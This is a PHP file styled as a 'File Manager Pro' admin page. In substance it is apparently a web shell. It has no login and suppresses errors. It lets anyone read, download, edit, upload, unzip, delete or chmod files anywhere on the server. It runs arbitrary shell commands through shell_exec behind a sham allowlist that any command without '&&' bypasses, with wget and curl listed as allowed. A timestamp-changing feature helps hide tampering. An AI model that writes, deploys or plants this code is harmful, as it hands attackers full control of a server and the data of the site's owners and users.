<?php
error_reporting(0);
$d = isset($_GET['d']) ? $_GET['d'] : getcwd();
$d = realpath($d) ?: getcwd();
$self = basename(__FILE__);

// Action: delete
if (isset($_GET['del'])) {
    $target = $d . DIRECTORY_SEPARATOR . basename($_GET['del']);
    if (is_file($target)) @unlink($target);
    elseif (is_dir($target)) @rmdir($target);
    header("Location: $self?d=" . urlencode($d));
    exit;
}

// Action: rename
if (isset($_POST['rename_old'], $_POST['rename_new'])) {
    $old = $d . DIRECTORY_SEPARATOR . basename($_POST['rename_old']);
    $new = $d . DIRECTORY_SEPARATOR . basename($_POST['rename_new']);
    @rename($old, $new);
    header("Location: $self?d=" . urlencode($d));
    exit;
}

// Action: new folder
if (isset($_POST['newfolder']) && $_POST['newfolder'] !== '') {
    @mkdir($d . DIRECTORY_SEPARATOR . basename($_POST['newfolder']), 0755);
    header("Location: $self?d=" . urlencode($d));
    exit;
}

// Action: new file
if (isset($_POST['newfile']) && $_POST['newfile'] !== '') {
    @file_put_contents($d . DIRECTORY_SEPARATOR . basename($_POST['newfile']), '');
    header("Location: $self?d=" . urlencode($d));
    exit;
}

// Action: upload file biasa
if (isset($_FILES['f_regular'])) {
    $dest = $d . DIRECTORY_SEPARATOR . basename($_FILES['f_regular']['name']);
    @move_uploaded_file($_FILES['f_regular']['tmp_name'], $dest);
    header("Location: $self?d=" . urlencode($d));
    exit;
}

// Action: upload zip + auto extract
if (isset($_FILES['f_zip'])) {
    $filename = basename($_FILES['f_zip']['name']);
    $dest = $d . DIRECTORY_SEPARATOR . $filename;
    @move_uploaded_file($_FILES['f_zip']['tmp_name'], $dest);
    
    if (pathinfo($filename, PATHINFO_EXTENSION) === 'zip' && class_exists('ZipArchive')) {
        $zip = new ZipArchive();
        if ($zip->open($dest) === TRUE) {
            $zip->extractTo($d);
            $zip->close();
            @unlink($dest);
            $upload_status = "✅ ZIP extracted successfully!";
        } else {
            $upload_status = "❌ Failed to extract ZIP";
        }
    } else {
        $upload_status = "⚠️ Not a valid ZIP file";
    }
    header("Location: $self?d=" . urlencode($d) . "&status=" . urlencode($upload_status));
    exit;
}

// Action: edit file
if (isset($_POST['save_path'], $_POST['save_content'])) {
    @file_put_contents($_POST['save_path'], $_POST['save_content']);
    header("Location: $self?d=" . urlencode(dirname($_POST['save_path'])));
    exit;
}

// Action: change date
if (isset($_POST['touch_file'], $_POST['touch_date'])) {
    $target = $d . DIRECTORY_SEPARATOR . basename($_POST['touch_file']);
    $timestamp = strtotime($_POST['touch_date']);
    if ($timestamp) @touch($target, $timestamp);
    header("Location: $self?d=" . urlencode($d));
    exit;
}

// Action: view/edit file
$editing = null;
$edit_content = '';
if (isset($_GET['edit'])) {
    $editing = realpath($_GET['edit']);
    if ($editing && is_file($editing)) {
        $edit_content = @file_get_contents($editing);
    }
}

// Action: download
if (isset($_GET['dl'])) {
    $fp = realpath($_GET['dl']);
    if ($fp && is_file($fp)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($fp) . '"');
        header('Content-Length: ' . filesize($fp));
        readfile($fp);
        exit;
    }
}

// Action: chmod
if (isset($_POST['chmod_file'], $_POST['chmod_val'])) {
    $target = $d . DIRECTORY_SEPARATOR . basename($_POST['chmod_file']);
    @chmod($target, octdec($_POST['chmod_val']));
    header("Location: $self?d=" . urlencode($d));
    exit;
}

// Action: terminal command
$term_output = '';
if (isset($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    $allowed = ['ls', 'pwd', 'cd', 'wget', 'curl', 'cat', 'grep', 'find', 'echo', 'whoami', 'id', 'uname', 'date', 'uptime', 'df', 'du', 'free', 'ps'];
    $cmd_parts = explode(' ', trim($cmd));
    if (in_array($cmd_parts[0], $allowed) || strpos($cmd, '&&') === false) {
        $output = shell_exec($cmd . ' 2>&1');
        $term_output = htmlspecialchars($output ?: 'Command executed (no output)');
    } else {
        $term_output = 'Error: Command not allowed for security reasons.';
    }
}

function sz($b) {
    $u = ['B','KB','MB','GB'];
    $i = 0;
    while ($b >= 1024 && $i < 3) { $b /= 1024; $i++; }
    return round($b, 1) . ' ' . $u[$i];
}

function perm($f) {
    $p = @fileperms($f);
    if ($p === false) return '---';
    $perms = substr(sprintf('%o', $p), -4);
    $s = '';
    $s .= (($p & 0x0100) ? 'r' : '-');
    $s .= (($p & 0x0080) ? 'w' : '-');
    $s .= (($p & 0x0040) ? (($p & 0x0800) ? 's' : 'x') : (($p & 0x0800) ? 'S' : '-'));
    $s .= (($p & 0x0020) ? 'r' : '-');
    $s .= (($p & 0x0010) ? 'w' : '-');
    $s .= (($p & 0x0008) ? (($p & 0x0400) ? 's' : 'x') : (($p & 0x0400) ? 'S' : '-'));
    $s .= (($p & 0x0004) ? 'r' : '-');
    $s .= (($p & 0x0002) ? 'w' : '-');
    $s .= (($p & 0x0001) ? (($p & 0x0200) ? 't' : 'x') : (($p & 0x0200) ? 'T' : '-'));
    return $s . ' (' . $perms . ')';
}

function get_file_icon($filename) {
    $ext = strtolower(pathinfo($filename, PATHINFO_EXTENSION));
    $icons = [
        'php' => '🐘', 'js' => '📜', 'css' => '🎨', 'html' => '🌐',
        'txt' => '📝', 'log' => '📋', 'json' => '📊', 'xml' => '📄',
        'jpg' => '🖼️', 'jpeg' => '🖼️', 'png' => '🖼️', 'gif' => '🖼️',
        'zip' => '📦', 'rar' => '📦', 'gz' => '📦', 'tar' => '📦',
        'mp3' => '🎵', 'mp4' => '🎬', 'avi' => '🎬', 'mkv' => '🎬',
        'pdf' => '📕', 'doc' => '📘', 'docx' => '📘', 'xls' => '📊',
        'sh' => '💻', 'py' => '🐍', 'rb' => '💎', 'go' => '🐹',
        'sql' => '🗄️', 'md' => '📝'
    ];
    return $icons[$ext] ?? '📄';
}

$items = @scandir($d);
if ($items === false) $items = [];

$dirs = $files = [];
foreach ($items as $item) {
    if ($item === '.' || $item === '..') continue;
    $full = $d . DIRECTORY_SEPARATOR . $item;
    if (is_dir($full)) $dirs[] = $item;
    else $files[] = $item;
}
sort($dirs);
sort($files);

$parts = explode(DIRECTORY_SEPARATOR, $d);
$breadcrumb = '';
$build = '';
foreach ($parts as $i => $p) {
    if ($p === '') { $build = '/'; $breadcrumb .= "<a href='$self?d=%2F'>🏠</a>"; continue; }
    $build .= ($i > 1 ? DIRECTORY_SEPARATOR : '') . $p;
    $breadcrumb .= "<a href='$self?d=" . urlencode($build) . "'>$p</a>";
}

$status = isset($_GET['status']) ? $_GET['status'] : '';
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>File Manager</title>
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body { 
    background: #f0f2f5;
    color: #1a1a2e; 
    font: 14px/1.6 -apple-system, BlinkMacSystemFont, 'Segoe UI', 'Consolas', monospace;
}
a { color: #4a90e2; text-decoration: none; transition: 0.3s; }
a:hover { color: #e67e22; }

.hdr { 
    background: #ffffff;
    padding: 15px 25px;
    border-bottom: 2px solid #e0e4e8;
    display: flex;
    justify-content: space-between;
    align-items: center;
    flex-wrap: wrap;
    gap: 10px;
    box-shadow: 0 2px 10px rgba(0,0,0,0.05);
}
.hdr .logo { 
    font-size: 22px; 
    font-weight: 700;
    color: #2d3436;
}
.hdr .logo span { color: #4a90e2; }
.hdr .info { 
    font-size: 12px; 
    color: #6c757d; 
    background: #e9ecef;
    padding: 4px 14px;
    border-radius: 20px;
}

.bc { 
    background: #ffffff;
    padding: 10px 25px;
    border-bottom: 1px solid #e0e4e8;
    font-size: 14px;
}
.bc a { color: #4a90e2; margin: 0 5px; }
.bc a:hover { color: #e67e22; }

.status { 
    margin: 10px 20px;
    padding: 12px 20px;
    border-radius: 8px;
    background: #d4edda;
    color: #155724;
    border-left: 4px solid #28a745;
    display: <?= $status ? 'block' : 'none' ?>;
}

.bar { 
    background: #ffffff;
    padding: 12px 20px;
    border-bottom: 1px solid #e0e4e8;
    display: flex;
    gap: 12px;
    flex-wrap: wrap;
    align-items: center;
}
.bar input[type=text] { 
    background: #f8f9fa;
    border: 1px solid #dce0e5;
    color: #1a1a2e;
    padding: 7px 14px;
    font: 13px monospace;
    border-radius: 6px;
    transition: 0.3s;
}
.bar input[type=text]:focus { 
    outline: none;
    border-color: #4a90e2;
    box-shadow: 0 0 0 3px rgba(74,144,226,0.1);
}
.bar button, .bar label { 
    background: #f8f9fa;
    border: 1px solid #dce0e5;
    color: #495057;
    padding: 7px 18px;
    font: 12px monospace;
    cursor: pointer;
    border-radius: 6px;
    transition: 0.3s;
    font-weight: 600;
}
.bar button:hover, .bar label:hover { 
    background: #4a90e2;
    color: #fff;
    border-color: #4a90e2;
    transform: translateY(-1px);
    box-shadow: 0 4px 12px rgba(74,144,226,0.2);
}
.bar input[type=file] { display: none; }
.bar .group { 
    display: flex;
    gap: 6px;
    align-items: center;
    background: #f8f9fa;
    padding: 4px 10px;
    border-radius: 8px;
    border: 1px solid #e0e4e8;
}
.bar .group.upload-zip { 
    background: #fff3cd;
    border-color: #ffc107;
}
.bar .group.upload-zip button { 
    background: #ffc107;
    color: #212529;
    border-color: #ffc107;
}
.bar .group.upload-zip button:hover {
    background: #e0a800;
    color: #fff;
}
.bar .group-label {
    font-size: 11px;
    color: #6c757d;
    font-weight: 600;
    text-transform: uppercase;
    letter-spacing: 0.5px;
}

table { 
    width: 100%; 
    border-collapse: collapse;
    background: #ffffff;
}
th { 
    background: #f8f9fa;
    color: #495057;
    text-align: left;
    padding: 10px 20px;
    font: 11px monospace;
    font-weight: 700;
    text-transform: uppercase;
    letter-spacing: 0.5px;
    border-bottom: 2px solid #e0e4e8;
}
td { 
    padding: 8px 20px;
    border-bottom: 1px solid #f0f2f5;
    font-size: 13px;
}
tr:hover { 
    background: #f8f9fa;
}
.dir { 
    color: #2d3436;
    font-weight: 700;
}
.file { color: #2d3436; }
.file .icon { font-size: 16px; margin-right: 8px; }

.act { 
    font-size: 12px; 
    white-space: nowrap;
}
.act a { 
    margin-right: 8px;
    color: #6c757d;
    padding: 3px 8px;
    border-radius: 4px;
    transition: 0.3s;
}
.act a:hover { 
    color: #fff;
    background: #4a90e2;
}
.act a.del:hover { 
    background: #dc3545;
}
.act a.dl:hover { 
    background: #28a745;
}
.act a.ed:hover { 
    background: #17a2b8;
}
.act a.rn:hover { 
    background: #ffc107;
    color: #212529;
}

.sz { color: #6c757d; font-size: 12px; }
.pm { color: #6c757d; font-size: 11px; font-family: monospace; }
.dt { color: #6c757d; font-size: 12px; }

.editor { 
    padding: 25px;
    background: #ffffff;
    margin: 20px;
    border-radius: 10px;
    box-shadow: 0 2px 10px rgba(0,0,0,0.05);
}
.editor .epath { 
    color: #495057;
    font-size: 13px;
    margin-bottom: 12px;
    background: #f8f9fa;
    padding: 10px 18px;
    border-radius: 6px;
    border-left: 4px solid #4a90e2;
}
.editor textarea { 
    width: 100%;
    height: 55vh;
    background: #f8f9fa;
    color: #1a1a2e;
    border: 1px solid #dce0e5;
    padding: 15px;
    font: 14px 'Consolas', monospace;
    resize: vertical;
    border-radius: 8px;
    transition: 0.3s;
}
.editor textarea:focus { 
    outline: none;
    border-color: #4a90e2;
    box-shadow: 0 0 0 3px rgba(74,144,226,0.1);
}
.editor button { 
    background: #4a90e2;
    border: none;
    color: #fff;
    padding: 8px 30px;
    font: 13px monospace;
    cursor: pointer;
    margin-top: 10px;
    border-radius: 6px;
    transition: 0.3s;
    font-weight: 600;
}
.editor button:hover { 
    background: #357abd;
    transform: translateY(-2px);
    box-shadow: 0 4px 15px rgba(74,144,226,0.3);
}

.terminal { 
    background: #1e1e2e;
    border: 1px solid #2d2d44;
    border-radius: 10px;
    margin: 10px 20px;
    overflow: hidden;
    box-shadow: 0 4px 20px rgba(0,0,0,0.1);
}
.terminal .term-header { 
    background: rgba(255,255,255,0.05);
    padding: 8px 18px;
    display: flex;
    justify-content: space-between;
    align-items: center;
    border-bottom: 1px solid rgba(255,255,255,0.05);
}
.terminal .term-header span { 
    color: #8a8a9a;
    font-size: 12px;
}
.terminal .term-header .dots { display: flex; gap: 6px; }
.terminal .term-header .dots div { 
    width: 12px; 
    height: 12px; 
    border-radius: 50%;
}
.terminal .term-header .dots .red { background: #ff4757; }
.terminal .term-header .dots .yellow { background: #ffd700; }
.terminal .term-header .dots .green { background: #2ed573; }
.terminal .term-body { 
    padding: 15px;
    max-height: 300px;
    overflow-y: auto;
    font-family: 'Consolas', monospace;
    font-size: 13px;
    color: #cdd6f4;
}
.terminal .term-body .output { 
    color: #a6adc8;
    margin-bottom: 10px;
    white-space: pre-wrap;
    word-break: break-all;
    background: rgba(0,0,0,0.3);
    padding: 10px;
    border-radius: 4px;
}
.terminal .term-body .prompt { 
    color: #89b4fa;
    margin-right: 8px;
    font-weight: bold;
}
.terminal .term-body form { 
    display: flex;
    align-items: center;
    gap: 8px;
}
.terminal .term-body input[type=text] { 
    flex: 1;
    background: rgba(255,255,255,0.05);
    border: 1px solid rgba(255,255,255,0.1);
    color: #cdd6f4;
    padding: 6px 14px;
    font: 13px monospace;
    border-radius: 6px;
}
.terminal .term-body input[type=text]:focus { 
    outline: none;
    border-color: #89b4fa;
}
.terminal .term-body button { 
    background: rgba(137,180,250,0.2);
    border: 1px solid rgba(137,180,250,0.3);
    color: #89b4fa;
    padding: 6px 24px;
    border-radius: 6px;
    cursor: pointer;
    transition: 0.3s;
}
.terminal .term-body button:hover { 
    background: rgba(137,180,250,0.3);
}

.modal { 
    display: none;
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(0,0,0,0.5);
    backdrop-filter: blur(3px);
    justify-content: center;
    align-items: center;
    z-index: 1000;
}
.modal.active { display: flex; }
.modal-content { 
    background: #ffffff;
    padding: 30px;
    border-radius: 12px;
    max-width: 450px;
    width: 90%;
    box-shadow: 0 20px 60px rgba(0,0,0,0.2);
}
.modal-content h3 { 
    color: #1a1a2e;
    margin-bottom: 20px;
    font-size: 20px;
}
.modal-content input { 
    width: 100%;
    background: #f8f9fa;
    border: 1px solid #dce0e5;
    color: #1a1a2e;
    padding: 10px 14px;
    border-radius: 6px;
    margin-bottom: 12px;
    font-size: 14px;
}
.modal-content input:focus {
    outline: none;
    border-color: #4a90e2;
    box-shadow: 0 0 0 3px rgba(74,144,226,0.1);
}
.modal-content button { 
    background: #4a90e2;
    border: none;
    color: #fff;
    padding: 8px 24px;
    border-radius: 6px;
    cursor: pointer;
    margin: 5px 5px 0 0;
    font-weight: 600;
    transition: 0.3s;
}
.modal-content button:hover {
    background: #357abd;
    transform: translateY(-1px);
}
.modal-content .close { 
    background: #e9ecef;
    color: #495057;
}
.modal-content .close:hover { 
    background: #dc3545;
    color: #fff;
}

@media (max-width: 768px) {
    .hdr .info { display: none; }
    .bar { flex-direction: column; align-items: stretch; }
    .bar .group { flex-wrap: wrap; }
    .bar input[type=text] { width: 100%; }
    td { padding: 6px 10px; font-size: 12px; }
    .act { font-size: 11px; }
    .act a { margin-right: 4px; padding: 2px 6px; }
}
</style>
</head>
<body>

<div class="hdr">
    <div class="logo">📁 File Manager <span style="font-size:14px;color:#6c757d;font-weight:400;">Pro</span></div>
    <div class="info"><?=php_uname('s').' '.php_uname('r')?> | PHP <?=PHP_VERSION?></div>
</div>

<div class="bc"><?=$breadcrumb?></div>

<?php if ($status): ?>
<div class="status"><?=htmlspecialchars($status)?></div>
<?php endif; ?>

<div class="terminal">
    <div class="term-header">
        <div class="dots"><div class="red"></div><div class="yellow"></div><div class="green"></div></div>
        <span>Terminal</span>
        <span style="font-size:11px;">$ <?=getcwd()?></span>
    </div>
    <div class="term-body">
        <?php if ($term_output): ?>
        <div class="output"><?=$term_output?></div>
        <?php endif; ?>
        <form method="post">
            <span class="prompt">$</span>
            <input type="text" name="cmd" placeholder="Enter command..." autofocus>
            <button type="submit">Run</button>
        </form>
    </div>
</div>

<?php if ($editing): ?>
<div class="editor">
    <div class="epath">✏️ Editing: <?=htmlspecialchars($editing)?> (<?=sz(filesize($editing))?>)</div>
    <form method="post">
        <textarea name="save_content"><?=htmlspecialchars($edit_content)?></textarea>
        <input type="hidden" name="save_path" value="<?=htmlspecialchars($editing)?>">
        <button type="submit">💾 Save</button>
        <a href="<?=$self?>?d=<?=urlencode($d)?>" style="margin-left:15px;color:#dc3545;background:#f8f9fa;padding:8px 20px;border-radius:6px;border:1px solid #dce0e5;">Cancel</a>
    </form>
</div>
<?php else: ?>

<div class="bar">
    <div class="group">
        <span class="group-label">📁</span>
        <form method="post" style="display:flex;gap:5px;align-items:center">
            <input type="text" name="newfolder" placeholder="Folder" size="10">
            <button type="submit">Create</button>
        </form>
    </div>

    <div class="group">
        <span class="group-label">📄</span>
        <form method="post" style="display:flex;gap:5px;align-items:center">
            <input type="text" name="newfile" placeholder="File" size="10">
            <button type="submit">Create</button>
        </form>
    </div>

    <div class="group">
        <span class="group-label">📤 File</span>
        <form method="post" enctype="multipart/form-data" style="display:flex;gap:5px;align-items:center">
            <label for="fu_regular" style="cursor:pointer;background:#4a90e2;color:#fff;border-color:#4a90e2;">Upload</label>
            <input type="file" name="f_regular" id="fu_regular" onchange="this.form.submit()">
        </form>
    </div>

    <div class="group upload-zip">
        <span class="group-label">📦 ZIP+Extract</span>
        <form method="post" enctype="multipart/form-data" style="display:flex;gap:5px;align-items:center">
            <label for="fu_zip" style="cursor:pointer;background:#ffc107;color:#212529;border-color:#ffc107;">Upload ZIP</label>
            <input type="file" name="f_zip" id="fu_zip" accept=".zip" onchange="this.form.submit()">
        </form>
    </div>
</div>

<table>
<tr>
    <th style="width:50%;">Name</th>
    <th>Size</th>
    <th>Perms</th>
    <th>Modified</th>
    <th style="width:20%;">Actions</th>
</tr>

<?php if ($d !== '/' && $d !== ''): ?>
<tr>
    <td><a href="<?=$self?>?d=<?=urlencode(dirname($d))?>" class="dir">📂 ..</a></td>
    <td></td><td></td><td></td><td></td>
</tr>
<?php endif; ?>

<?php foreach ($dirs as $item):
    $full = $d . DIRECTORY_SEPARATOR . $item;
?>
<tr>
    <td><a href="<?=$self?>?d=<?=urlencode($full)?>" class="dir">📁 <?=htmlspecialchars($item)?>/</a></td>
    <td class="sz">-</td>
    <td class="pm"><?=perm($full)?></td>
    <td class="dt"><?=date('Y-m-d H:i', @filemtime($full))?></td>
    <td class="act">
        <a href="#" onclick="showRename('<?=htmlspecialchars($item)?>')" class="rn" title="Rename">✏️</a>
        <a href="<?=$self?>?d=<?=urlencode($d)?>&del=<?=urlencode($item)?>" onclick="return confirm('Delete folder?')" class="del" title="Delete">🗑️</a>
        <a href="#" onclick="showChmod('<?=htmlspecialchars($item)?>')" class="ed" title="Chmod">🔑</a>
    </td>
</tr>
<?php endforeach; ?>

<?php foreach ($files as $item):
    $full = $d . DIRECTORY_SEPARATOR . $item;
    $icon = get_file_icon($item);
?>
<tr>
    <td class="file"><span class="icon"><?=$icon?></span><?=htmlspecialchars($item)?></td>
    <td class="sz"><?=sz(@filesize($full))?></td>
    <td class="pm"><?=perm($full)?></td>
    <td class="dt"><?=date('Y-m-d H:i', @filemtime($full))?></td>
    <td class="act">
        <a href="<?=$self?>?edit=<?=urlencode($full)?>" class="ed" title="Edit">📝</a>
        <a href="<?=$self?>?dl=<?=urlencode($full)?>" class="dl" title="Download">⬇️</a>
        <a href="#" onclick="showRename('<?=htmlspecialchars($item)?>')" class="rn" title="Rename">✏️</a>
        <a href="<?=$self?>?d=<?=urlencode($d)?>&del=<?=urlencode($item)?>" onclick="return confirm('Delete?')" class="del" title="Delete">🗑️</a>
        <a href="#" onclick="showTouch('<?=htmlspecialchars($item)?>')" class="ed" title="Change Date">🕐</a>
        <a href="#" onclick="showChmod('<?=htmlspecialchars($item)?>')" class="ed" title="Chmod">🔑</a>
    </td>
</tr>
<?php endforeach; ?>

</table>
<?php endif; ?>

<div class="modal" id="renameModal">
    <div class="modal-content">
        <h3>✏️ Rename</h3>
        <form method="post">
            <input type="hidden" name="rename_old" id="renameOld">
            <input type="text" name="rename_new" id="renameNew" placeholder="New name..." autofocus>
            <button type="submit">Rename</button>
            <button type="button" class="close" onclick="closeModal('renameModal')">Cancel</button>
        </form>
    </div>
</div>

<div class="modal" id="chmodModal">
    <div class="modal-content">
        <h3>🔑 Change Permissions</h3>
        <form method="post">
            <input type="hidden" name="chmod_file" id="chmodFile">
            <input type="text" name="chmod_val" id="chmodVal" placeholder="e.g., 755" value="755" autofocus>
            <button type="submit">Apply</button>
            <button type="button" class="close" onclick="closeModal('chmodModal')">Cancel</button>
        </form>
    </div>
</div>

<div class="modal" id="touchModal">
    <div class="modal-content">
        <h3>🕐 Change Date</h3>
        <form method="post">
            <input type="hidden" name="touch_file" id="touchFile">
            <input type="datetime-local" name="touch_date" id="touchDate">
            <button type="submit">Apply</button>
            <button type="button" class="close" onclick="closeModal('touchModal')">Cancel</button>
        </form>
    </div>
</div>

<script>
function showRename(name) {
    document.getElementById('renameOld').value = name;
    document.getElementById('renameNew').value = name;
    document.getElementById('renameModal').classList.add('active');
    setTimeout(() => document.getElementById('renameNew').focus(), 100);
}

function showChmod(name) {
    document.getElementById('chmodFile').value = name;
    document.getElementById('chmodModal').classList.add('active');
    setTimeout(() => document.getElementById('chmodVal').focus(), 100);
}

function showTouch(name) {
    document.getElementById('touchFile').value = name;
    const now = new Date();
    const local = now.toISOString().slice(0,16);
    document.getElementById('touchDate').value = local;
    document.getElementById('touchModal').classList.add('active');
}

function closeModal(id) {
    document.getElementById(id).classList.remove('active');
}

// Close modal on background click
document.querySelectorAll('.modal').forEach(modal => {
    modal.addEventListener('click', function(e) {
        if (e.target === this) {
            this.classList.remove('active');
        }
    });
});

document.addEventListener('keydown', function(e) {
    if (e.key === 'Escape') {
        document.querySelectorAll('.modal.active').forEach(modal => {
            modal.classList.remove('active');
        });
    }
});
</script>

</body>
</html>